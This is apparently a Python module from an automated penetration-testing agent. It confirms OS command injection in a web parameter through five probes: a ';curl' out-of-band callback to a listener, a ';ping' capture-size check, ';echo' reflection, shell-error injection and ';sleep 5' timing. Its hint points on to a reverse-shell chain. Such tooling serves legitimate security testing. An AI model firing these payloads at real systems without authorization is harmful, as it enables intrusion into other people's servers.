"""confirm_cmd_injection — cascade through 5 confirmation methods.

Used by playbook `confirm_command_injection` and called directly by the
agent when a candidate cmd-injection signal surfaces during recon. Each
method is independent; cascade returns on the first positive, OR
returns passed=False with a per-method attempt log if all fail.

Methods (in order, ordered by reliability + speed):
  1. OOB callback   — embed curl http://<bridge_ip>:<port>/X, watch listener
  2. PCAP-size      — fire net-event payload, compare PCAP size delta
  3. Output reflect — embed echo HH-<rand>, check response body
  4. Error inject   — broken syntax, check for shell parse errors
  5. Time-delay     — ;sleep 5, ≥4s response delta = positive
"""
import re
import secrets
import time
from dataclasses import dataclass

from hellhound.agent.engine_steps import register_step
from hellhound.agent.engine_steps._context import StepContext
from hellhound.agent.engine_steps._finding import EvidenceError, validate_finding
from hellhound.agent.engine_steps._result import StepResult
from hellhound.postex.reverse_listener import ReverseListener as _ReverseListener
from hellhound.vault.schema import (
    CommandEvidence,
    Evidence,
    Finding,
    ObservationEvidence,
)

_OOB_POLL_WINDOW_S = 10.0
_OOB_POLL_INTERVAL_S = 0.5
_TIME_DELAY_THRESHOLD_S = 4.0
_REFLECT_PREFIX = "HH-"

_SHELL_ERROR_PATTERNS = (
    re.compile(r"sh:\s+\d+:\s+Syntax error", re.IGNORECASE),
    re.compile(r"unexpected token", re.IGNORECASE),
    re.compile(r"unterminated quoted string", re.IGNORECASE),
    re.compile(r"command not found", re.IGNORECASE),
    re.compile(r"/bin/sh:\s+\d+:", re.IGNORECASE),
)


@dataclass(frozen=True)
class _CascadeAttempt:
    method: str
    evidence_text: str
    payload: str
    succeeded: bool


def _method_oob_callback(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Embed curl to a sandbox listener; positive if listener gets a hit."""
    bridge = ctx.sandbox.bridge_ip
    listener_id = f"L-{secrets.token_hex(3)}"
    listener = _ReverseListener.start(sandbox=ctx.sandbox, listener_id=listener_id)
    try:
        token = secrets.token_hex(4)
        payload = f";curl http://{bridge}:{listener.port}/oob-{token}"
        url_with_payload = f"{target}{'&' if '?' in target else '?'}{vector}={payload}"

        ctx.http("GET", url_with_payload, timeout=8)

        deadline = time.monotonic() + _OOB_POLL_WINDOW_S
        while time.monotonic() < deadline:
            chunk = listener.poll()
            if chunk and ("Connection from" in chunk or token in chunk):
                return _CascadeAttempt(
                    method="oob_callback",
                    evidence_text=chunk[:500],
                    payload=payload,
                    succeeded=True,
                )
            time.sleep(_OOB_POLL_INTERVAL_S)
    finally:
        listener.stop()

    return None  # no signal in window


def _method_pcap_size(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Compare PCAP file sizes baseline vs payload-triggered.

    Only applicable if args declare a download_path (e.g., '/download');
    otherwise skip — no point hitting endpoints that don't return PCAPs.
    """
    download_path = ctx.args.get("download_path")
    if not download_path:
        return None

    base_host_m = re.match(r"https?://[^/]+", target)
    if base_host_m is None:
        return None
    base_host = base_host_m.group(0)

    # Baseline: call /capture with no payload; capture redirect id from Location.
    baseline_url = f"{target}{'&' if '?' in target else '?'}{vector}=baseline"
    baseline_resp = ctx.http("GET", baseline_url, timeout=8)
    baseline_id = _extract_redirect_id(baseline_resp.stdout or "")

    # Payload: trigger extra network event.
    payload = f";ping -c 3 {ctx.sandbox.bridge_ip}"
    triggered_url = f"{target}{'&' if '?' in target else '?'}{vector}={payload}"
    triggered_resp = ctx.http("GET", triggered_url, timeout=10)
    triggered_id = _extract_redirect_id(triggered_resp.stdout or "")

    if baseline_id is None or triggered_id is None:
        return None

    baseline_size = _extract_content_length(
        ctx.http("GET", f"{base_host}{download_path}/{baseline_id}", timeout=8).stdout or ""
    )
    triggered_size = _extract_content_length(
        ctx.http("GET", f"{base_host}{download_path}/{triggered_id}", timeout=8).stdout or ""
    )
    if baseline_size is None or triggered_size is None:
        return None
    if triggered_size > baseline_size + 100:
        return _CascadeAttempt(
            method="pcap_size",
            evidence_text=f"PCAP size delta: baseline={baseline_size}B, triggered={triggered_size}B",
            payload=payload,
            succeeded=True,
        )
    return None


def _method_output_reflection(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Embed `;echo HH-<rand>`; positive if the marker appears in the response."""
    token = secrets.token_hex(4)
    marker = f"{_REFLECT_PREFIX}{token}"
    payload = f";echo {marker}"
    url = f"{target}{'&' if '?' in target else '?'}{vector}={payload}"

    response = ctx.http("GET", url, timeout=8)
    if marker in (response.stdout or ""):
        return _CascadeAttempt(
            method="output_reflection",
            evidence_text=f"marker '{marker}' echoed in response",
            payload=payload,
            succeeded=True,
        )
    return None


def _method_error_injection(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Send broken syntax; positive if response shows shell parse errors."""
    payload = "';\""
    url = f"{target}{'&' if '?' in target else '?'}{vector}={payload}"
    response = ctx.http("GET", url, timeout=8)
    body = response.stdout or ""
    for pat in _SHELL_ERROR_PATTERNS:
        m = pat.search(body)
        if m:
            return _CascadeAttempt(
                method="error_injection",
                evidence_text=f"shell error pattern matched: {m.group(0)}",
                payload=payload,
                succeeded=True,
            )
    return None


def _method_time_delay(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Compare baseline vs `;sleep 5`. ≥_TIME_DELAY_THRESHOLD_S = positive."""
    baseline_url = f"{target}{'&' if '?' in target else '?'}{vector}=baseline-{secrets.token_hex(3)}"

    t0 = time.monotonic()
    ctx.http("GET", baseline_url, timeout=15)
    baseline_s = time.monotonic() - t0

    payload = ";sleep 5"
    delayed_url = f"{target}{'&' if '?' in target else '?'}{vector}={payload}"
    t0 = time.monotonic()
    ctx.http("GET", delayed_url, timeout=15)
    delayed_s = time.monotonic() - t0

    delta = delayed_s - baseline_s
    if delta >= _TIME_DELAY_THRESHOLD_S:
        return _CascadeAttempt(
            method="time_delay",
            evidence_text=f"response delta {delta:.2f}s (baseline {baseline_s:.2f}s, delayed {delayed_s:.2f}s)",
            payload=payload,
            succeeded=True,
        )
    return None


def _extract_host(url: str) -> str:
    m = re.match(r"https?://([^:/]+)", url)
    return m.group(1) if m else "unknown"


def _extract_port(url: str) -> int:
    m = re.match(r"https?://[^:/]+:(\d+)", url)
    if m:
        return int(m.group(1))
    return 443 if url.startswith("https://") else 80


def _extract_redirect_id(http_response_text: str) -> str | None:
    m = re.search(r"Location:\s*\S*/(\d+)", http_response_text)
    return m.group(1) if m else None


def _extract_content_length(http_response_text: str) -> int | None:
    m = re.search(r"Content-Length:\s*(\d+)", http_response_text, re.IGNORECASE)
    return int(m.group(1)) if m else None


def _format_finding_body(finding: Finding, attempt: _CascadeAttempt) -> str:
    return (
        f"# {finding.title}\n\n"
        f"Confirmed via `{attempt.method}` cascade method.\n\n"
        f"## Payload\n```\n{attempt.payload}\n```\n\n"
        f"## Evidence excerpt\n```\n{attempt.evidence_text[:500]}\n```\n"
    )


@register_step(
    name="confirm_cmd_injection",
    description=(
        "Confirm an OS command-injection candidate by cascading through 5 "
        "methods (OOB callback, PCAP-size delta, output reflection, error "
        "injection, time-delay). Returns passed=True with a Finding when "
        "any method confirms. Args: target (URL), vector (param name)."
    ),
    input_schema={
        "type": "object",
        "properties": {
            "target": {"type": "string"},
            "vector": {"type": "string"},
        },
        "required": ["target", "vector"],
    },
    default_timeout_s=120,  # OOB poll alone can take 10s x 5 methods
)
def step_confirm_cmd_injection(ctx: StepContext) -> StepResult:
    """Cascade through 5 cmd-injection confirmation methods; return on first positive."""
    target = str(ctx.args.get("target", ""))
    vector = str(ctx.args.get("vector", ""))
    if not target or not vector:
        return StepResult(passed=False, message="target and vector required")

    methods = (
        _method_oob_callback,
        _method_pcap_size,
        _method_output_reflection,
        _method_error_injection,
        _method_time_delay,
    )
    attempts: list[_CascadeAttempt] = []
    for fn in methods:
        try:
            attempt = fn(ctx, target=target, vector=vector)
        except Exception as exc:
            attempts.append(_CascadeAttempt(
                method=fn.__name__.replace("_method_", ""),
                evidence_text=f"crashed: {exc}",
                payload="",
                succeeded=False,
            ))
            continue
        if attempt is not None and attempt.succeeded:
            # The cascade's proof is non-HTTP in nature (a listener callback,
            # a PCAP-size delta, a timing delta, or a marker/shell-error
            # captured from the response body). Carry the real probe payload
            # and the real captured proof as CommandEvidence — never a
            # fabricated HTTP status.
            evidence: list[Evidence] = [
                ObservationEvidence(text=f"{attempt.method}: {attempt.evidence_text}"),
                CommandEvidence(
                    cmd=f"{vector}={attempt.payload}",
                    output_excerpt=attempt.evidence_text[:200],
                ),
            ]
            try:
                finding = validate_finding(Finding(
                    id=ctx.vault.next_finding_id(),
                    title=f"Command injection in {vector} on {target}",
                    host=_extract_host(target),
                    port=_extract_port(target),
                    cvss=9.8,
                    cwe="CWE-78",
                    cvss_vector="AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                    status="confirmed",
                    evidence=evidence,
                ))
            except EvidenceError as exc:
                # Proof did not hold up to validation — treat this method as
                # not-confirmed and let the cascade continue to the next one.
                attempts.append(_CascadeAttempt(
                    method=attempt.method,
                    evidence_text=f"rejected by validate_finding: {exc}",
                    payload=attempt.payload,
                    succeeded=False,
                ))
                continue
            slug = re.sub(r"[^a-z0-9]+", "-", vector.lower()).strip("-")
            path = f"findings/{finding.id}-cmd-inject-{slug}.md"
            ctx.vault.write_note(
                path=path,
                model=finding,
                body=_format_finding_body(finding, attempt),
            )
            return StepResult(
                passed=True,
                evidence=evidence,
                message=f"confirmed via {attempt.method}",
                finding_id=finding.id,
                next_hint="proceed to RCE chain: payload_gen → upload → reverse_listener → target_shell",
            )
        if attempt is not None:
            attempts.append(attempt)

    return StepResult(
        passed=False,
        message=f"all 5 cascade methods failed; tried {[a.method for a in attempts]}",
    )
